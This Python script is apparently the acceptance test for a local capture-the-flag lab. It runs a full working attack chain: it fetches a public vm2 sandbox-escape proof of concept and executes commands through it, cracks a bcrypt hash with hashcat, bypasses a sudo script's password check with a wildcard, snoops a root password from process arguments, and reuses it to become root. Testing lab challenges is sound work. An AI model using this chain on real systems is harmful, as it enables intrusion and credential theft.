#!/usr/bin/env python3
"""Player-side Codify acceptance: HTTP sandbox escape, SQLite, SSH and sudo."""
from __future__ import annotations

import json
import os
import re
import subprocess
import tempfile
import threading
import time
from pathlib import Path

import paramiko
import requests

ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs/codify"
BASE_URL = os.environ.get("CODIFY_BASE_URL", "http://127.0.0.1:18080")
SSH_PORT = int(os.environ.get("CODIFY_SSH_PORT", "10022"))
VERSION = "1.0.0"
POC_URL = (
    "https://gist.githubusercontent.com/leesh3288/"
    "381b230b04936dd4d74aaf90cc8bb244/raw/"
    "d81fa7d550ab05bf8e97c83ca4b8cb801483a90e/"
    "vm2_3.9.16_sandbox_escape.md"
)

manifest = json.loads((LAB / "flags" / "releases" / f"{VERSION}.json").read_text())
credentials = json.loads((LAB / "credentials" / "releases" / f"{VERSION}.json").read_text())
USER_FLAG = manifest["flags"]["user"]
ROOT_FLAG = manifest["flags"]["root"]
JOSHUA_PASSWORD = credentials["joshua_password"]
ROOT_PASSWORD = credentials["root_password"]
EXPECTED_HASH = "$2a$12$SOn8Pf6z8fO/nVsNbAAequ/P6vLRJJl7gCUEiYBU2iLHn4G/p/Zw2"


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def upstream_payload(command: str) -> str:
    response = requests.get(POC_URL, timeout=20)
    require(response.status_code == 200, "pinned upstream CVE PoC could not be downloaded")
    match = re.search(r"const code = `([\s\S]*?)`", response.text)
    require(match is not None, "upstream CVE PoC format changed")
    payload = match.group(1)
    marker = "execSync('touch pwned')"
    require(marker in payload, "upstream CVE PoC command marker changed")
    replacement = "execSync(" + json.dumps(command) + ").toString()"
    return payload.replace(marker, replacement, 1)


def run_editor(code: str) -> str:
    response = requests.post(BASE_URL + "/run", json={"code": code}, timeout=20)
    require(response.status_code == 200, f"editor returned HTTP {response.status_code}")
    result = response.json()
    require(result.get("ok") is True, "editor reported an execution error: " + str(result.get("error")))
    return str(result.get("result", ""))


def connect_ssh() -> paramiko.SSHClient:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="joshua",
        password=JOSHUA_PASSWORD,
        timeout=12,
        auth_timeout=12,
        banner_timeout=12,
        allow_agent=False,
        look_for_keys=False,
    )
    return client


def ssh_command(client: paramiko.SSHClient, command: str, password: str | None = None,
                get_pty: bool = False, timeout: int = 30) -> tuple[str, str, int]:
    stdin, stdout, stderr = client.exec_command(command, get_pty=get_pty, timeout=timeout)
    if password is not None:
        stdin.write(password + "\n")
        stdin.flush()
        try:
            stdin.channel.shutdown_write()
        except Exception:
            pass
    out = stdout.read().decode("utf-8", "replace")
    err = stderr.read().decode("utf-8", "replace")
    return out, err, stdout.channel.recv_exit_status()


def crack_hash(hash_value: str) -> None:
    with tempfile.TemporaryDirectory(prefix="codify-hashcat-") as temp:
        hash_file = Path(temp) / "joshua.hash"
        output_file = Path(temp) / "cracked.txt"
        hash_file.write_text(hash_value + "\n", encoding="ascii")
        subprocess.run(
            [
                "hashcat", "-m", "3200", "-a", "0", "--force",
                "--potfile-disable", "--outfile", str(output_file),
                "--outfile-format", "2", str(hash_file),
                str(LAB / "tests" / "ci-wordlist.txt"),
            ],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            timeout=180,
            check=False,
        )
        require(output_file.is_file(), "Hashcat did not produce a recovered password")
        recovered = output_file.read_text(encoding="utf-8").splitlines()
        require(JOSHUA_PASSWORD in recovered, "Hashcat did not recover the expected password")


def main() -> None:
    identity = run_editor(upstream_payload("id -un"))
    require(identity.strip() == "svc", "the real sandbox escape did not execute as svc")
    print("PASS: upstream vm2 3.9.16 CVE PoC escapes to the svc process.", flush=True)

    query = "sqlite3 /var/www/contact/tickets.db \"SELECT password FROM users WHERE username='joshua';\""
    hash_value = run_editor(upstream_payload(query)).strip()
    require(hash_value == EXPECTED_HASH, "sandbox foothold did not retrieve the real SQLite bcrypt hash")
    print("PASS: the inactive Contact SQLite database yielded Joshua's bcrypt hash.", flush=True)

    crack_hash(hash_value)
    print("PASS: Hashcat mode 3200 recovered the SSH password.", flush=True)

    client = connect_ssh()
    try:
        out, _err, status = ssh_command(client, "cat /home/joshua/user.txt")
        require(status == 0 and out.strip() == USER_FLAG, "SSH joshua did not return the exact User Flag")
        print("PASS: SSH joshua returned the exact User Flag.", flush=True)

        listing, _err, status = ssh_command(
            client, "sudo -S -p '' -l", password=JOSHUA_PASSWORD, get_pty=True
        )
        require(status == 0 and "/opt/scripts/mysql-backup.sh" in listing,
                "sudo policy does not expose the original backup utility")

        monitor = r"""bash -c 'needle="/usr/bin/my"; needle="${needle}sql"; pflag="-"; pflag="${pflag}p";
for i in $(seq 1 5000); do
  for f in /proc/[0-9]*/cmdline; do
    [ -r "$f" ] || continue
    cmd=$(tr "\000" " " < "$f" 2>/dev/null || true)
    case "$cmd" in *"$needle"*"$pflag"*) printf "%s\n" "$cmd"; exit 0 ;; esac
  done
  sleep 0.01
done
exit 1'"""
        _monitor_in, monitor_out, monitor_err = client.exec_command(monitor, timeout=60)
        captured: dict[str, str] = {}

        def collect() -> None:
            captured["stdout"] = monitor_out.read().decode("utf-8", "replace")
            captured["stderr"] = monitor_err.read().decode("utf-8", "replace")
            captured["status"] = str(monitor_out.channel.recv_exit_status())

        thread = threading.Thread(target=collect, daemon=True)
        thread.start()
        time.sleep(0.2)

        backup_in, backup_out, backup_err = client.exec_command(
            "sudo -S -p '' /opt/scripts/mysql-backup.sh", get_pty=True, timeout=60
        )
        backup_in.write(JOSHUA_PASSWORD + "\n*\n")
        backup_in.flush()
        try:
            backup_in.channel.shutdown_write()
        except Exception:
            pass
        backup_stdout = backup_out.read().decode("utf-8", "replace")
        backup_stderr = backup_err.read().decode("utf-8", "replace")
        backup_status = backup_out.channel.recv_exit_status()
        thread.join(timeout=60)

        require(backup_status == 0, "the real backup utility failed: " + backup_stderr[-500:])
        require("Password confirmed!" in backup_stdout, "the Bash glob comparison did not accept the wildcard")
        require("Backing up database: codify" in backup_stdout, "the real database backup did not run")
        require("stdout" in captured, "the unprivileged process monitor did not finish")
        found = re.search(r"-p([^\s]+)", captured["stdout"])
        require(found is not None, "the root database password was not visible in process arguments")
        require(found.group(1) == ROOT_PASSWORD, "the observed database process argument was unexpected")
        print("PASS: sudo Bash glob comparison and unprivileged process-argument disclosure.", flush=True)

        out, _err, status = ssh_command(
            client, "su - root -c 'cat /root/root.txt'",
            password=ROOT_PASSWORD, get_pty=True
        )
        require(status == 0 and out.strip() == ROOT_FLAG, "su root did not return the exact Root Flag")
        print("PASS: credential reuse authenticated as root and returned the exact Root Flag.", flush=True)
    finally:
        client.close()


if __name__ == "__main__":
    main()
